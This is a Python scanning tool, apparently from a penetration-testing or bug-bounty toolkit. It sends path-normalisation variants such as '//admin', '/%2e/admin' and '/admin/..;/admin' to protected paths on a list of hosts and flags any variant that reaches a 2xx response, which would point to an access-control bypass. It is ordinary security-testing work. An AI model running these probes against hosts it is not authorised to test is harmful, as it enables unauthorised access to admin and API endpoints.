#!/usr/bin/env python3
"""path_variants.py - path-normalisation matrix (backlog C8).

A WAF and a backend disagree about what a path means: `//admin`, `/admin/.`,
`/%2e/admin`, `/admin;`, `/ADMIN` can reach the handler the canonical path
denies. This tool baselines a few protected paths per host and only mutates the
ones that look protected (401/403/404/405), then flags any variant that changes
the status class or the size materially.

    python3 path_variants.py --campaign ~/work/example-campaign [--hosts 20]

Output:
  state/path_variants.tsv      host  base  variant  status  size  body_sha  baseline_status
  state/path_variants_flags.json   host+base -> {variant: [status, size]}
Doctrine: one request at a time per host, 2 hosts in parallel, GET only.
"""
import argparse
import hashlib
import json
import os
import subprocess
import sys
import tempfile
from concurrent.futures import ThreadPoolExecutor

CAMP = os.environ.get("AIYZEN_CAMPAIGN", os.path.expanduser("~/work/example-campaign"))
UA = "Mozilla/5.0 (X11; Linux x86_64) aiyzen-path-variants"
BASES = ["/admin", "/api", "/login"]
PROTECTED = {"401", "403", "404", "405"}


def variants(base):
    return [
        "//" + base.lstrip("/"),
        base + "/",
        base + "/.",
        base + "%20",
        base + "?",
        "/./" + base.lstrip("/"),
        "/%2e" + base,
        base + ";",
        base.upper(),
        base + "/..;/" + base.lstrip("/"),
        base + "%2f",
    ]


def get(host, path):
    with tempfile.TemporaryDirectory() as td:
        body = os.path.join(td, "b")
        r = subprocess.run(["curl", "-sS", "-L", "-m", "12", "-A", UA, "-o", body, "-w",
                            "%{http_code}\t%{size_download}\t%{url_effective}", f"https://{host}{path}"],
                           capture_output=True, text=True)
        if r.returncode != 0:
            return "0", "0", "", ""
        code, size, final = (r.stdout.split("\t") + ["", "", ""])[:3]
        try:
            data = open(body, "rb").read()
        except OSError:
            data = b""
        return code, size, hashlib.sha256(data).hexdigest()[:12], final


def job(host):
    rows, flags = [], {}
    for base in BASES:
        st, sz, sha, _ = get(host, base)
        rows.append((host, base, "(baseline)", st, sz, sha, st))
        if st not in PROTECTED:
            continue
        for v in variants(base):
            vst, vsz, vsha, vfinal = get(host, v)
            rows.append((host, base, v, vst, vsz, vsha, st))
            changed_class = vst[:1] != st[:1] and vst[:1] == "2"  # a reachable 2xx answer
            login = "/login" in (vfinal or "")
            if vst != "0" and changed_class and not login:
                flags.setdefault(f"{host}{base}", {})[v] = [vst, vsz, st, sz]
    return rows, flags


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--campaign", default=CAMP)
    ap.add_argument("--hosts", type=int, default=20)
    a = ap.parse_args()
    camp = os.path.abspath(os.path.expanduser(a.campaign))
    try:
        hosts = [l.strip() for l in open(os.path.join(camp, "state", "live.txt")) if l.strip()][: a.hosts]
    except OSError:
        sys.exit("no state/live.txt")
    rows, allflags = [], {}
    with ThreadPoolExecutor(max_workers=2) as ex:
        for r, f in ex.map(job, hosts):
            rows.extend(r)
            allflags.update(f)
    with open(os.path.join(camp, "state", "path_variants.tsv"), "w") as fh:
        fh.write("host\tbase\tvariant\tstatus\tsize\tbody_sha\tbaseline_status\n")
        for r in rows:
            fh.write("\t".join(map(str, r)) + "\n")
    json.dump(allflags, open(os.path.join(camp, "state", "path_variants_flags.json"), "w"), indent=2)
    print(f"{len(hosts)} hosts, {len(rows)} requests, {len(allflags)} flagged host+base pair(s)")
    for k, v in list(allflags.items())[:6]:
        print(f"  {k:45s} {json.dumps(v)[:100]}")


if __name__ == "__main__":
    main()
